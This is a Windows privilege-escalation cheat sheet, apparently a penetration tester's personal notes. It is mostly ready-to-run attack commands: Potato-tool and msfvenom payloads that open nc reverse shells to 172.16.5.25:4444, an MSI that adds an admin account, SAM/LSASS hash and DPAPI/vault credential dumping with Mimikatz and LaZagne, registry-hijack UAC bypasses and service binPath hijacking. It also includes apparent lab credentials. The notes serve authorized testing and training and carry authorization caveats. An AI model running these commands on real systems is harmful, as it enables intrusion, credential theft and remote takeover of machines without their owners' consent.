# 🔝WinPeas_Flow
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

Windows Privilege Escalation

> [!WARNING] Shell and interpretation rules
> - Commands are not interchangeable between CMD, PowerShell, and a Linux attack box.
> - Enumeration output is a lead, not proof of escalation. Confirm effective permissions, execution identity, and the actual path to higher privileges.
> - Perform credential-access and exploit testing only on systems you are authorized to assess.
>
> ### Quick Wins – Check These First

> [!EXAMPLE] Quick Wins
> ```powershell
> # Who am I and what privileges do I have?
> whoami
> whoami /all                # Full token info including privileges
> whoami /groups             # Group memberships
> whoami /priv               # Token privileges
> 
> # System information
> systeminfo
> systeminfo | findstr /i "OS Version"
> hostname
> net user                   # List users
> net localgroup administrators   # Members of local admin group
> 
> # Environment variables (credentials stored here sometimes)
> # CMD only
> set
> # PowerShell
> Get-ChildItem Env:
> ```

### Token Privileges (High Value)

> [!EXAMPLE] Token Privileges
> ```powershell
> # SeImpersonatePrivilege may enable token-impersonation techniques, subject to OS/build and service context.
> # SeAssignPrimaryTokenPrivilege is distinct; it is NOT a drop-in equivalent to SeImpersonatePrivilege.
> # Neither privilege alone guarantees escalation; verify account, OS build, and technique prerequisites.
> # SeBackupPrivilege → Read any file (SAM/SYSTEM dump)
> # SeRestorePrivilege → Write any file
> # SeDebugPrivilege → Debug/inject into processes (dump LSASS)
> # SeTakeOwnershipPrivilege → Take ownership of any object
> 
> # PrintSpoofer applicability depends on Windows build, token privileges, and service context.
> PrintSpoofer.exe -i -c cmd
> PrintSpoofer.exe -c "nc.exe 172.16.5.25 4444 -e cmd"
> 
> # GodPotato compatibility varies by build/runtime and execution context; do not assume universal support.
> GodPotato.exe -cmd "cmd /c whoami"
> GodPotato.exe -cmd "nc.exe 172.16.5.25 4444 -e cmd.exe"
> 
> # JuicyPotato is a legacy technique with CLSID, COM-launch, architecture, and OS/build prerequisites.
> JuicyPotato.exe -l 1337 -p C:\Windows\System32\cmd.exe -a "/c nc.exe 172.16.5.25 4444 -e cmd.exe" -t *
> ```

### Service Misconfigurations

> [!EXAMPLE] Service Misconfigurations
> ```powershell
> # CMD: WMIC is deprecated and may be absent on newer Windows versions.
> wmic service get name,displayname,pathname,startmode | findstr /i "Auto"
> # PowerShell alternative
> Get-CimInstance Win32_Service | Where-Object StartMode -eq "Auto" | Select-Object Name,StartName,StartMode,PathName
> # Inspect candidate service (CMD)
> sc.exe qc <servicename>
> 
> # Writable service binary (replace binary with malicious one)
> icacls "C:\Program Files\<Service>\<service.exe>"
> # Look for (F) full control or (W) write for current user
> 
> # Writable service directory
> # If you can write to the directory, place a malicious binary with same name
> 
> # Weak service permissions (change service binary path)
> accesschk.exe -uwcqv "Authenticated Users" * /accepteula
> accesschk.exe -uwcqv "forend" * /accepteula
> # SERVICE_CHANGE_CONFIG may permit changes; verify permissions and service identity first.
> # CMD syntax; disruptive to the service. Use only in a lab and restore the original binPath.
> sc.exe qc <service>
> sc.exe config <service> binPath= "C:\Windows\System32\cmd.exe /c whoami > C:\Windows\Temp\svc-check.txt"
> sc.exe stop <service> && sc.exe start <service>
> ```

### Registry & Stored Credentials

> [!EXAMPLE] Registry & Stored Credentials
> ```powershell
> # Search registry for passwords
> reg query HKLM /f password /t REG_SZ /s
> reg query HKCU /f password /t REG_SZ /s
> 
> # AutoLogon credentials (often plaintext!)
> reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
> 
> # VNC stored password
> reg query "HKCU\Software\ORL\WinVNC3\Password"
> reg query "HKCU\Software\TightVNC\Server"
> 
> # PuTTY saved session settings may expose connection/proxy details; session passwords are generally not saved in cleartext.
> reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s
> 
> # PowerShell history
> type C:\Users\forend\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
> Get-Content (Get-PSReadLineOption).HistorySavePath
> 
> # Search files for passwords
> # CMD: recursive search; /m prints matching filenames only.
> findstr /s /i /m /c:"password" *.txt *.ini *.config *.xml *.bat *.ps1
> # CMD filename hunt; broad recursive searches can be slow.
> dir /s /b *pass* *cred* *vnc* *.config 2>nul
> # PowerShell alternative: Get-ChildItem -Recurse -File -ErrorAction SilentlyContinue
> ```

### SAM/SYSTEM Hash Dump

> [!EXAMPLE] SAM/SYSTEM Hash Dump
> ```powershell
> # If you have admin/SYSTEM access – dump local hashes
> # Method 1: Volume Shadow Copy (bypasses file locks)
> vssadmin create shadow /for=C:
> # Replace <N> with the actual shadow-copy number shown by this command.
> vssadmin list shadows
> copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy<N>\Windows\System32\config\SAM C:\SAM
> copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy<N>\Windows\System32\config\SYSTEM C:\SYSTEM
> 
> # Method 2: reg save
> reg save HKLM\SAM C:\SAM
> reg save HKLM\SYSTEM C:\SYSTEM
> 
> # Crack offline with secretsdump (on attacker)
> secretsdump.py -sam SAM -system SYSTEM LOCAL
> 
> # Method 3: Mimikatz requires sufficient rights; LSASS protections/build may block access. Debug privilege alone is not a guarantee.
> mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"
> mimikatz.exe "token::elevate" "lsadump::sam" "exit"
> ```

### Scheduled Tasks

> [!EXAMPLE] Scheduled Tasks
> ```powershell
> # List all scheduled tasks
> schtasks /query /fo LIST /v
> # Show enabled tasks and their run-as identity; review output because identities vary.
> Get-ScheduledTask | Where-Object { $_.State -ne "Disabled" } | Select-Object TaskPath,TaskName,State,@{Name="RunAs";Expression={$_.Principal.UserId}}
> 
> # Look for tasks running as SYSTEM with writable script/binary paths
> # CMD findstr does not use \| as an OR operator in this form.
> schtasks /query /fo LIST /v | findstr /i /c:"TaskName:" /c:"Run As User:" /c:"Task To Run:"
> ```

### Automated Windows Enumeration

> [!EXAMPLE] Automated Windows Enumeration
> ```powershell
> # WinPEAS – most comprehensive (upload and run)
> .\winPEASx64.exe
> .\winPEASx64.exe quiet > winpeas_out.txt
> # Check this version's supported arguments before assuming "systeminfo" is a valid category.
> .\winPEASx64.exe -h
> 
> # PrivescCheck PowerShell script (no binary needed)
> . .\PrivescCheck.ps1; Invoke-PrivescCheck -Extended -Report PrivescCheck_Report
> 
> # PowerUp (PowerSploit – older but reliable)
> . .\PowerUp.ps1; Invoke-AllChecks
> 
> # Seatbelt (offensive .NET situational awareness)
> .\Seatbelt.exe -group=all > seatbelt_out.txt
> .\Seatbelt.exe -group=user > seatbelt_user.txt    # User-focused checks only
> .\Seatbelt.exe CredEnum                           # Enumerate stored credentials
> ```

---

### AlwaysInstallElevated (MSI Privesc)

> [!EXAMPLE] AlwaysInstallElevated
> ```powershell
> # Check if both registry keys are set to 1 (both must be enabled)
> reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
> reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
> # In PowerShell:
> Get-ItemProperty HKLM:\Software\Policies\Microsoft\Windows\Installer
> Get-ItemProperty HKCU:\Software\Policies\Microsoft\Windows\Installer
> 
> # If both = 1, generate malicious MSI payload
> msfvenom -p windows/shell_reverse_tcp LHOST=172.16.5.25 LPORT=4444 -f msi -o privesc.msi
> # OR add a local admin user:
> msfvenom -p windows/adduser USER=hacker PASS=Hacker123! -f msi -o adduser.msi
> 
> # Execute on target
> msiexec /quiet /qn /i C:\Temp\privesc.msi
> 
> # Metasploit check
> use exploit/windows/local/always_install_elevated
> ```

### DLL Hijacking

> [!EXAMPLE] DLL Hijacking
> ```powershell
> # Step 1: Find services/applications looking for missing DLLs
> # Use Process Monitor (Procmon) on a test machine with same config:
> # Filter: Result = NAME NOT FOUND, Path ends with .dll
> 
> # Step 2: Check DLL search order for a service
> # DLL search order depends on load method, packaging, redirection, KnownDLLs, Safe DLL Search Mode,
> # and process configuration. Do not treat one fixed list as universal.
> # Confirm the missing-DLL attempt with Procmon and verify a privileged process searches a writable location.
> 
> # Step 3: Inspect PATH directories for writable permissions (CMD syntax, not PowerShell).
> echo %PATH%
> # Review each candidate directory and its effective/inherited ACLs individually.
> icacls "C:\Path\To\CandidateDirectory"
> 
> # Step 4: Generate malicious DLL
> msfvenom -p windows/shell_reverse_tcp LHOST=172.16.5.25 LPORT=4444 -f dll -o <missing_dll_name>.dll
> 
> # Step 5: Place DLL in writable directory and restart service
> sc stop <service> && sc start <service>
> 
> # PowerUp/PowerSploit function names vary by version; do not assume these functions exist.
> Get-Command *DLL* -ErrorAction SilentlyContinue
> # Confirm a real DLL load attempt, writable search location, privileged process identity, and trigger.
> ```

### DPAPI – Credential Extraction

> [!EXAMPLE] DPAPI
> ```powershell
> # DPAPI protects user- or machine-scoped data. Decryption depends on context, master-key availability,
> # credential type, and sometimes domain backup keys. A password or SYSTEM access alone does not guarantee decryption.
> 
> # Find DPAPI credential files
> dir C:\Users\forend\AppData\Local\Microsoft\Credentials\ /a
> dir C:\Users\forend\AppData\Roaming\Microsoft\Credentials\ /a
> 
> # Find DPAPI Master Keys
> dir C:\Users\forend\AppData\Roaming\Microsoft\Protect\ /a /s
> 
> # Decrypt with mimikatz (if SYSTEM or user session)
> mimikatz# sekurlsa::dpapi
> mimikatz# dpapi::cred /in:C:\Users\forend\AppData\Local\Microsoft\Credentials\<file>
> mimikatz# dpapi::masterkey /in:C:\Users\forend\AppData\Roaming\Microsoft\Protect\S-1-5-21-3842939050-3880317879-2865463114\<file> /password:Klmcargo2
> 
> # SharpDPAPI – .NET DPAPI extraction
> .\SharpDPAPI.exe credentials             # Extract all credentials
> .\SharpDPAPI.exe triage                  # Triage all DPAPI artifacts
> .\SharpDPAPI.exe machinemasterkeys       # Machine-level master keys (needs admin)
> 
> # DPAPI tooling syntax is project/version-specific; "dpapi.py" is not a universal Impacket CLI.
> # Confirm the installed tool and its --help output before relying on these subcommands.
> ```

### LAPS (Local Administrator Password Solution)

> [!EXAMPLE] LAPS
> ```powershell
> # Legacy Microsoft LAPS uses ms-Mcs-AdmPwd; Windows LAPS may use msLAPS-Password or encrypted
> # Windows LAPS attributes depending on configuration. Read access is ACL-controlled.
> # Check if LAPS is installed on target
> dir "C:\Program Files\LAPS\CSE\"
> Get-Command Get-AdmPwdPassword -ErrorAction SilentlyContinue
> 
> # Requires a domain context, ActiveDirectory module, and permission to read the attribute.
> # Legacy LAPS example; the attribute may not be used on Windows LAPS deployments.
> Get-ADComputer -Identity <computername> -Properties ms-Mcs-AdmPwd | Select-Object Name,ms-Mcs-AdmPwd
> # For Windows LAPS, inspect configured msLAPS-* attributes and their ACLs.
> 
> # From Linux (netexec)
> netexec ldap 172.16.5.5 -u forend -p Klmcargo2 -M laps
> netexec smb 172.16.5.25 -u forend -p Klmcargo2 -M laps
> 
> # pyLAPS CLI options vary by project/version; run the installed tool with --help and verify syntax.
> 
> # Check who can read LAPS passwords
> Find-AdmPwdExtendedRights -Identity <OU>    # PowerView
> ```

### UAC Bypass (Windows)

> [!EXAMPLE] UAC Bypass
> ```powershell
> # Check UAC level
> reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
> # Common ConsentPromptBehaviorAdmin values:
> # 0 = Elevate without prompting
> # 1 = Prompt for credentials on secure desktop
> # 2 = Prompt for consent on secure desktop
> # 3 = Prompt for credentials
> # 4 = Prompt for consent
> # 5 = Prompt for consent for non-Windows binaries (common default)
> # This value alone does not prove a UAC bypass is possible.
> 
> # Method 1: fodhelper registry hijack — legacy lab technique; applicability depends on build,
> # token integrity, policy, and mitigations.
> New-Item "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force
> New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force
> Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "cmd /c start C:\Temp\shell.exe"
> Start-Process "C:\Windows\System32\fodhelper.exe"
> 
> # Method 2: eventvwr registry hijack — legacy lab technique; not universally applicable.
> New-Item "HKCU:\Software\Classes\mscfile\shell\open\command" -Force
> Set-ItemProperty "HKCU:\Software\Classes\mscfile\shell\open\command" -Name "(default)" -Value "cmd.exe"
> Start-Process eventvwr.exe
> 
> # Method 3: Metasploit
> use exploit/windows/local/bypassuac_fodhelper
> use exploit/windows/local/bypassuac_eventvwr
> use post/multi/recon/local_exploit_suggester    # Find applicable local exploits
> 
> # UACME – comprehensive UAC bypass collection
> # https://github.com/hfiref0x/UACME
> .\Akagi64.exe 23    # Method 23 = fodhelper
> .\Akagi64.exe 41    # Method 41 = schtasks
> ```

### Credential Manager & Browser Credentials

> [!EXAMPLE] Credential Manager & Browser Credentials
> ```powershell
> # Windows Credential Manager
> cmdkey /list                         # List stored credentials
> vaultcmd /list                       # Vault info
> vaultcmd /listcreds:"Windows Credentials" /all
> 
> # Dump Credential Manager with mimikatz
> mimikatz# vault::cred
> mimikatz# vault::list
> 
> # LaZagne – comprehensive credential dumping (browsers, email, databases, etc.)
> .\LaZagne.exe all
> .\LaZagne.exe browsers
> .\LaZagne.exe windows
> .\LaZagne.exe sysadmin
> 
> # SharpChrome features/syntax vary by release; check tool help and target browser version.
> # Browser credential/cookie access may be blocked by profile encryption, browser version, or OS protections.
> 
> # From Linux (if you have access to user's profile)
> python3 pypykatz.py registry --sam SAM --system SYSTEM
> ```


---

### PrivEsc Decision Checklist

> [!CHECK] Follow this order
> 1. **Identity:** `whoami /all` — record user, groups, integrity level, and enabled privileges.
> 2. **Host:** `systeminfo`, OS build, architecture, patch level, domain/workgroup, and security controls.
> 3. **Services:** identify auto-start services, service account, executable path, unquoted path segments, binary/directory ACLs, and service-control permissions.
> 4. **Tasks:** identify privileged task identities, executable/script paths, arguments, triggers, and write permissions.
> 5. **Credentials:** inspect authorized-access locations such as configuration files, history, Credential Manager, unattended-install files, and DPAPI artifacts.
> 6. **Configuration weaknesses:** AlwaysInstallElevated, LAPS access, registry/service ACLs, DLL load paths, and UAC context.
> 7. **Validate:** prove the prerequisites and impact in a controlled way; a suspicious setting is not proof of a working escalation path.
> 8. **Cleanup:** restore service/task/registry changes, remove test artifacts, and document evidence and remediation.

> [!WARNING] Common false positives
> - A path containing spaces is not automatically an exploitable unquoted service path; a writable candidate path segment and privileged execution are also required.
> - A writable service binary/directory is not useful if a privileged service never executes it.
> - A listed token privilege does not prove a specific Potato technique works on that build.
> - A credential file is not necessarily decryptable without the correct user/machine context or DPAPI master key.
> - A LAPS attribute existing in the schema does not mean the target uses it or that the current account can read it.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WINPE_HUB]]  ·  Manual home → [[README]]

